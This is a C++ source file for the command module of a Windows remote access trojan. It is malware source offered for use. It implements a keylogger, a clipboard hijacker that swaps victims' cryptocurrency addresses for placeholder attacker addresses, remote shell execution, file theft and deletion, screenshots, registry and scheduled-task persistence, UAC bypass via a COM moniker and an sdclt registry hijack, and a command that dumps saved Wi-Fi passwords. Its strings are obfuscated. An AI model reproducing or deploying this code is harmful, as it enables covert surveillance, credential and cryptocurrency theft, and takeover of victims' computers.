// rat/commands.cpp
#include "commands.hpp"
#include "../stealer/screenshot.hpp"
#include "../stealer/system_info.hpp"
#include "../util/persist.hpp"
#include "../util/xstr.hpp"
#include "../util/config.hpp"
#include <windows.h>
#include <tlhelp32.h>
#include <filesystem>
#include <fstream>
#include <sstream>
#include <iomanip>
#include <thread>
#include <atomic>
#include <mutex>

namespace fs = std::filesystem;
namespace rat {

// ── Keylogger ────────────────────────────────────────────────────────────────

static std::atomic<bool> kl_run{false};
static std::atomic<DWORD> kl_tid{0};
static std::mutex         kl_mtx;
static std::string        kl_buf;

static void kl_thread() {
    kl_tid = GetCurrentThreadId();

    RAWINPUTDEVICE rid;
    rid.usUsagePage = 0x01;
    rid.usUsage     = 0x06;
    rid.dwFlags     = RIDEV_INPUTSINK;
    rid.hwndTarget  = nullptr; // nullptr obligatoire avec INPUTSINK
    if (!RegisterRawInputDevices(&rid, 1, sizeof(rid))) {
        kl_run = false;
        kl_tid = 0;
        return;
    }

    MSG msg;
    while (kl_run.load() && GetMessage(&msg, nullptr, 0, 0)) {
        if (msg.message == WM_INPUT) {
            UINT sz = 0;
            GetRawInputData(reinterpret_cast<HRAWINPUT>(msg.lParam),
                            RID_INPUT, nullptr, &sz, sizeof(RAWINPUTHEADER));
            if (sz == 0) { TranslateMessage(&msg); DispatchMessage(&msg); continue; }
            std::vector<BYTE> buf(sz);
            if (GetRawInputData(reinterpret_cast<HRAWINPUT>(msg.lParam),
                                RID_INPUT, buf.data(), &sz,
                                sizeof(RAWINPUTHEADER)) == sz) {
                auto* raw = reinterpret_cast<RAWINPUT*>(buf.data());
                if (raw->header.dwType == RIM_TYPEKEYBOARD) {
                    auto& kb = raw->data.keyboard;
                    if (kb.Flags == RI_KEY_MAKE) {
                        BYTE state[256] = {};
                        GetKeyboardState(state);
                        char ch[4] = {};
                        int r = ToAscii(kb.VKey, kb.MakeCode, state,
                                        reinterpret_cast<WORD*>(ch), 0);
                        if (r > 0) {
                            std::lock_guard<std::mutex> lg(kl_mtx);
                            kl_buf.append(ch, r);
                        }
                    }
                }
            }
        }
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    RAWINPUTDEVICE rid2{0x01, 0x06, RIDEV_REMOVE, nullptr};
    RegisterRawInputDevices(&rid2, 1, sizeof(rid2));
    kl_tid = 0;
}

// ── Clipper ──────────────────────────────────────────────────────────────────

static std::atomic<bool> clipper_run{false};

static void clipper_thread() {
    // FILL: remplacer par tes adresses
    const std::string btc_addr = XS("FILL_BTC_ADDRESS");
    const std::string eth_addr = XS("FILL_ETH_ADDRESS");
    const std::string sol_addr = XS("FILL_SOL_ADDRESS");
    std::string last;

    while (clipper_run.load()) {
        Sleep(400);
        if (!OpenClipboard(nullptr)) continue;
        HANDLE h = GetClipboardData(CF_TEXT);
        if (!h) { CloseClipboard(); continue; }
        SIZE_T sz  = GlobalSize(h);
        void*  ptr = GlobalLock(h);
        if (!ptr) { CloseClipboard(); continue; }
        std::string clip(static_cast<char*>(ptr),
                         static_cast<char*>(ptr) + strnlen(static_cast<char*>(ptr), sz));
        GlobalUnlock(h);
        CloseClipboard();

        if (clip == last || clip.empty()) continue;
        last = clip;

        std::string replace;
        // BTC legacy + SegWit
        if ((clip.size() >= 26 && clip.size() <= 35 &&
             (clip[0] == '1' || clip[0] == '3')) ||
            (clip.size() >= 42 && clip.size() <= 62 &&
             clip.substr(0, 3) == "bc1"))
            replace = btc_addr;
        // ETH / EVM
        else if (clip.size() == 42 && clip.substr(0, 2) == "0x")
            replace = eth_addr;
        // Solana : base58, 32-44 chars
        else if (clip.size() >= 32 && clip.size() <= 44 &&
                 clip.find_first_not_of(
                     "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz")
                     == std::string::npos)
            replace = sol_addr;

        if (replace.empty() || replace.find("FILL") != std::string::npos) continue;

        HGLOBAL m = GlobalAlloc(GMEM_MOVEABLE, replace.size() + 1);
        if (!m) continue;
        memcpy(GlobalLock(m), replace.c_str(), replace.size() + 1);
        GlobalUnlock(m);
        if (OpenClipboard(nullptr)) {
            EmptyClipboard();
            SetClipboardData(CF_TEXT, m);
            CloseClipboard();
            last = replace;
        }
    }
}

// ── Shell ────────────────────────────────────────────────────────────────────

static CommandResult shell_exec(const std::string& args) {
    std::string cmd = XS("cmd.exe /c ") + args + XS(" 2>&1");
    FILE* p = _popen(cmd.c_str(), "r");
    if (!p) return {false, XS("popen failed")};
    std::string out;
    char buf[4096];
    while (fgets(buf, sizeof(buf), p)) out += buf;
    _pclose(p);
    return {true, out.empty() ? XS("(no output)") : out};
}

// ── Dispatch ─────────────────────────────────────────────────────────────────

CommandResult dispatch(const std::string& cmd) {
    if (cmd.empty() || cmd[0] != '!') return {false, XS("Not a command")};

    std::istringstream ss(cmd.substr(1));
    std::string verb; ss >> verb;
    std::string rest; std::getline(ss, rest);
    if (!rest.empty() && rest[0] == ' ') rest = rest.substr(1);

    // ── !shell ───────────────────────────────────────────────────────────────
    if (verb == XS("shell"))
        return shell_exec(rest);

    // ── !download ────────────────────────────────────────────────────────────
    if (verb == XS("download")) {
        std::error_code ec;
        if (!fs::exists(rest, ec)) return {false, XS("Not found: ") + rest};
        return {true, XS(""), rest};
    }

    // ── !screenshot ──────────────────────────────────────────────────────────
    if (verb == XS("screenshot")) {
        std::string p = stealer::take_screenshot();
        return {!p.empty(), p.empty() ? XS("Failed") : XS("ok"), p};
    }

    // ── !ls ──────────────────────────────────────────────────────────────────
    if (verb == XS("ls")) {
        std::string target = rest.empty() ? "." : rest;
        std::ostringstream o;
        std::error_code ec;
        for (auto& e : fs::directory_iterator(target, ec))
            o << (e.is_directory() ? XS("[D] ") : XS("[F] "))
              << e.path().filename().string() << "\n";
        return {!ec, o.str().empty() ? XS("(empty)") : o.str()};
    }

    // ── !cd ──────────────────────────────────────────────────────────────────
    if (verb == XS("cd")) {
        std::error_code ec;
        fs::current_path(rest, ec);
        return {!ec, ec ? ec.message()
                        : XS("CWD: ") + fs::current_path(ec).string()};
    }

    // ── !rm ──────────────────────────────────────────────────────────────────
    if (verb == XS("rm")) {
        std::error_code ec;
        fs::remove_all(rest, ec);
        return {!ec, ec ? ec.message() : XS("Deleted: ") + rest};
    }

    // ── !ps ──────────────────────────────────────────────────────────────────
    if (verb == XS("ps")) {
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap == INVALID_HANDLE_VALUE)
            return {false, XS("Snapshot failed")};
        std::ostringstream o;
        PROCESSENTRY32 pe; pe.dwSize = sizeof(pe);
        if (Process32First(snap, &pe)) do {
            o << std::setw(6) << pe.th32ProcessID
              << "  " << pe.szExeFile << "\n";
        } while (Process32Next(snap, &pe));
        CloseHandle(snap);
        return {true, o.str()};
    }

    // ── !kill ────────────────────────────────────────────────────────────────
    if (verb == XS("kill")) {
        DWORD pid = 0;
        try { pid = static_cast<DWORD>(std::stoul(rest)); }
        catch (...) { return {false, XS("Invalid PID")}; }
        HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
        if (!h) return {false, XS("Cannot open ") + rest};
        bool ok = TerminateProcess(h, 1) != 0;
        CloseHandle(h);
        return {ok, ok ? XS("Killed ") + rest : XS("Failed")};
    }

    // ── !keylog ──────────────────────────────────────────────────────────────
    if (verb == XS("keylog")) {
        if (rest == XS("start")) {
            if (kl_run) return {false, XS("Already running")};
            kl_run = true;
            { std::lock_guard<std::mutex> lg(kl_mtx); kl_buf.clear(); }
            std::thread(kl_thread).detach();
            return {true, XS("Keylogger started")};
        }
        if (rest == XS("stop")) {
            if (!kl_run) return {false, XS("Not running")};
            kl_run = false;
            DWORD tid = kl_tid.load();
            if (tid) PostThreadMessageA(tid, WM_QUIT, 0, 0);
            return {true, XS("Keylogger stopped")};
        }
        if (rest == XS("dump")) {
            std::lock_guard<std::mutex> lg(kl_mtx);
            std::string out = kl_buf;
            kl_buf.clear();
            return {true, out.empty() ? XS("(nothing captured)") : out};
        }
        return {false, XS("Usage: !keylog start|stop|dump")};
    }

    // ── !persist ─────────────────────────────────────────────────────────────
    if (verb == XS("persist")) {
        char self[MAX_PATH];
        GetModuleFileNameA(nullptr, self, MAX_PATH);
        bool ok  = persist::add_registry_run(PERSIST_NAME(), self);
        ok       |= persist::add_scheduled_task(PERSIST_NAME(), self);
        return {ok, ok ? XS("Persistence installed") : XS("Failed")};
    }

    // ── !elevate ─────────────────────────────────────────────────────────────
    if (verb == XS("elevate")) {
        char self[MAX_PATH];
        GetModuleFileNameA(nullptr, self, MAX_PATH);

        CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);

        // Tentative 1 : COM elevation moniker
        BIND_OPTS3 bo{}; bo.cbStruct = sizeof(bo);
        bo.hwnd = nullptr; bo.dwClassContext = CLSCTX_LOCAL_SERVER;
        IShellDispatch2* pShell = nullptr;
        std::wstring moniker =
            L"Elevation:Administrator!new:{A3520371-DA7E-4E44-B05C-B2F87EF4C17E}";
        HRESULT hr = CoGetObject(moniker.c_str(), &bo,
                                 IID_IShellDispatch2,
                                 reinterpret_cast<void**>(&pShell));
        if (SUCCEEDED(hr) && pShell) {
            std::wstring ws(self, self + strlen(self));
            VARIANT vEmpty{}; vEmpty.vt = VT_EMPTY;
            VARIANT vFile{};  vFile.vt  = VT_BSTR;
            vFile.bstrVal = SysAllocString(ws.c_str());
            pShell->ShellExecuteW(vFile.bstrVal, vEmpty, vEmpty, vEmpty, vEmpty);
            SysFreeString(vFile.bstrVal);
            pShell->Release();
            CoUninitialize();
            return {true, XS("UAC bypass attempted (COM)")};
        }
        CoUninitialize();

        // Tentative 2 : sdclt fallback
        HKEY hk;
        std::string rp = XS("Software\\Classes\\exefile\\shell\\runas\\command");
        RegCreateKeyExA(HKEY_CURRENT_USER, rp.c_str(), 0, nullptr,
                        REG_OPTION_NON_VOLATILE, KEY_WRITE, nullptr, &hk, nullptr);
        RegSetValueExA(hk, nullptr, 0, REG_SZ,
                       reinterpret_cast<const BYTE*>(self),
                       static_cast<DWORD>(strlen(self) + 1));
        RegCloseKey(hk);
        ShellExecuteA(nullptr, XS("open").c_str(),
                      XS("C:\\Windows\\System32\\sdclt.exe").c_str(),
                      nullptr, nullptr, SW_HIDE);
        Sleep(2000);
        RegDeleteKeyA(HKEY_CURRENT_USER, rp.c_str());
        return {true, XS("UAC bypass attempted (sdclt)")};
    }

    // ── !clip ────────────────────────────────────────────────────────────────
    if (verb == XS("clip")) {
        std::istringstream css(rest);
        std::string sub; css >> sub;
        std::string text; std::getline(css, text);
        if (!text.empty() && text[0] == ' ') text = text.substr(1);

        if (sub == XS("get")) {
            if (!OpenClipboard(nullptr)) return {false, XS("Failed")};
            HANDLE h = GetClipboardData(CF_TEXT);
            if (!h) { CloseClipboard(); return {false, XS("Empty")}; }
            SIZE_T sz  = GlobalSize(h);
            void*  ptr = GlobalLock(h);
            std::string out(static_cast<char*>(ptr),
                            static_cast<char*>(ptr) +
                            strnlen(static_cast<char*>(ptr), sz));
            GlobalUnlock(h);
            CloseClipboard();
            return {true, out};
        }
        if (sub == XS("set")) {
            HGLOBAL m = GlobalAlloc(GMEM_MOVEABLE, text.size() + 1);
            if (!m) return {false, XS("Alloc failed")};
            memcpy(GlobalLock(m), text.c_str(), text.size() + 1);
            GlobalUnlock(m);
            if (!OpenClipboard(nullptr)) { GlobalFree(m); return {false, XS("Failed")}; }
            EmptyClipboard();
            SetClipboardData(CF_TEXT, m);
            CloseClipboard();
            return {true, XS("Set")};
        }
        return {false, XS("Usage: !clip get|set <text>")};
    }

    // ── !clipper ─────────────────────────────────────────────────────────────
    if (verb == XS("clipper")) {
        if (rest == XS("start")) {
            if (clipper_run) return {false, XS("Already running")};
            clipper_run = true;
            std::thread(clipper_thread).detach();
            return {true, XS("Clipper started")};
        }
        if (rest == XS("stop")) {
            clipper_run = false;
            return {true, XS("Clipper stopped")};
        }
        return {false, XS("Usage: !clipper start|stop")};
    }

    // ── !msgbox ──────────────────────────────────────────────────────────────
    if (verb == XS("msgbox")) {
        std::string msg = rest;
        std::thread([msg]() {
            MessageBoxA(nullptr, msg.c_str(),
                        XS("System"), MB_OK | MB_ICONINFORMATION);
        }).detach();
        return {true, XS("Shown")};
    }

    // ── !open ────────────────────────────────────────────────────────────────
    if (verb == XS("open")) {
        ShellExecuteA(nullptr, XS("open"), rest.c_str(),
                      nullptr, nullptr, SW_SHOWNORMAL);
        return {true, XS("Opened: ") + rest};
    }

    // ── !wifipass ────────────────────────────────────────────────────────────
    if (verb == XS("wifipass")) {
        return shell_exec(
            XS("for /f \"skip=9 tokens=1,2 delims=:\" %i in "
               "('netsh wlan show profiles') do "
               "@echo %j | findstr -i -v echo | "
               "netsh wlan show profile name=%j key=clear 2>nul "
               "| findstr \"Key Content\""));
    }

    // ── !sysinfo ─────────────────────────────────────────────────────────────
    if (verb == XS("sysinfo")) {
        auto sys = stealer::collect_system_info();
        return {true, stealer::format_system_info(sys)};
    }

    // ── !exit ────────────────────────────────────────────────────────────────
    if (verb == XS("exit")) ExitProcess(0);

    // ── !help ────────────────────────────────────────────────────────────────
    if (verb == XS("help")) return {true,
        XS("!shell <cmd>\n")
        XS("!download <path>\n")
        XS("!screenshot\n")
        XS("!ls [path]\n")
        XS("!cd <path>\n")
        XS("!rm <path>\n")
        XS("!ps\n")
        XS("!kill <pid>\n")
        XS("!keylog start|stop|dump\n")
        XS("!persist\n")
        XS("!elevate\n")
        XS("!clip get|set <text>\n")
        XS("!clipper start|stop\n")
        XS("!msgbox <text>\n")
        XS("!open <path>\n")
        XS("!wifipass\n")
        XS("!sysinfo\n")
        XS("!exit")};

    return {false, XS("Unknown command. Send !help")};
}

} // namespace rat